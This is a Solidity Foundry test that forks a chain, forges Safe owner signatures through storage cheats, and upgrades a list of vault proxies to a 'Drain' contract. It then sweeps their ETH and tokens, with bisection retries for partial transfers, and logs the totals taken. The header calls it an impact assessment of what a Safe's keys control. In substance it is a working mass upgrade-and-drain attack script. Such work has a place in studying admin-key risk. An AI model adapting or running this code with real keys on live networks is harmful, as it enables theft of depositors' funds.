// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// What the keys of a Safe take when it owns the upgrade admins of many vault contracts: it gives each new code that sends its tokens out.
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function envAddress(string calldata) external returns (address); function envAddress(string calldata, string calldata) external returns (address[] memory); function prank(address) external; function load(address, bytes32) external view returns (bytes32); function store(address, bytes32, bytes32) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
interface T { function balanceOf(address) external view returns (uint256); function decimals() external view returns (uint8); function symbol() external view returns (string memory); function transfer(address, uint256) external returns (bool); }
interface PA { function owner() external view returns (address); function upgradeAndCall(address, address, bytes calldata) external payable; }
interface S { function getThreshold() external view returns (uint256); function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32); function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, bytes calldata) external returns (bool); function nonce() external view returns (uint256); }
contract Drain { address immutable me = msg.sender; function go(address t, uint256 x) external returns (bool ok) { require(msg.sender == me); if (t == address(0)) (ok,) = me.call{value: x}(""); else (ok,) = t.call(abi.encodeCall(T.transfer, (me, x))); } }
contract ProxyOwner {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    bytes32 constant ADMIN = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103; S K; uint256[] ks; uint256[] sum;
    receive() external payable {}
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26738500); }
    function keys(uint256 n) internal { for (uint256 i; i < n; i++) ks.push(uint256(keccak256(abi.encode("pq proxy", i)))); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function order(address to, bytes memory d) internal returns (bool ok) { bytes memory r; bytes32 h = K.getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), K.nonce()); for (uint256 i; i < ks.length; i++) { (uint8 v, bytes32 a, bytes32 b) = vm.sign(ks[i], h); r = abi.encodePacked(r, a, b, v); } (ok,) = address(K).call(abi.encodeCall(S.execTransaction, (to, 0, d, 0, 0, 0, 0, address(0), address(0), r))); }
    function own(uint256 i) internal { vm.store(address(K), keccak256(abi.encode(vm.addr(ks[i]), uint256(2))), bytes32(uint256(1))); }
    function admin(address p) internal view returns (address) { return address(uint160(uint256(vm.load(p, ADMIN)))); }
    function send(address p, address t, uint256 x) internal returns (bool ok) { uint256 b = T(t).balanceOf(address(this)); try Drain(p).go(t, x) {} catch { return false; } return T(t).balanceOf(address(this)) > b; }
    function test_proxies() public {
        K = S(vm.envAddress("SAFE")); address[] memory p = vm.envAddress("PROXIES", ","); address[] memory tk = vm.envAddress("TOKENS", ","); uint256 t = K.getThreshold(); keys(t); emit log_named_uint("owner signatures needed", t);
        address im = address(new Drain()); bytes memory d = abi.encodeCall(PA.upgradeAndCall, (p[0], im, ""));
        require(!order(admin(p[0]), d), "unlisted"); emit log("test keys that are not owners: refused"); for (uint256 i; i + 1 < t; i++) own(i); require(!order(admin(p[0]), d), "short"); emit log("one forged key short: refused"); own(t - 1);
        for (uint256 i; i < p.length; i++) { address a = admin(p[i]); require(PA(a).owner() == address(K), "owner"); require(order(a, abi.encodeCall(PA.upgradeAndCall, (p[i], im, ""))), "upgrade"); } emit log_named_uint("contracts with new code, at once", p.length);
        for (uint256 k; k < tk.length; k++) sum.push(0); uint256 eth;
        for (uint256 i; i < p.length; i++) { emit log("----"); emit log_named_address("contract", p[i]); uint256 e = p[i].balance; if (e > 1e15) { uint256 b = address(this).balance; Drain(p[i]).go(address(0), e); eth += address(this).balance - b; emit log_named_uint("  TOOK ETH, thousandths", (address(this).balance - b) / 1e15); }
            for (uint256 k; k < tk.length; k++) { uint256 b = T(tk[k]).balanceOf(p[i]); uint256 u = 10 ** T(tk[k]).decimals() / 1000; if (b < u) continue; uint256 b0 = T(tk[k]).balanceOf(address(this)); if (!send(p[i], tk[k], b)) { uint256 st = b / 2; for (uint256 n; n < 14; n++) { if (st < u) break; send(p[i], tk[k], st); st /= 2; } }
                uint256 g = T(tk[k]).balanceOf(address(this)) - b0; sum[k] += g; emit log_named_uint(string.concat("  held of ", T(tk[k]).symbol(), ", thousandths"), b / u); emit log_named_uint("  TOOK", g / u); } }
        emit log("==== all"); emit log_named_uint("ETH, thousandths", eth / 1e15); for (uint256 k; k < tk.length; k++) if (sum[k] > 0) emit log_named_uint(string.concat(T(tk[k]).symbol(), ", thousandths"), sum[k] / (10 ** T(tk[k]).decimals() / 1000)); }
}
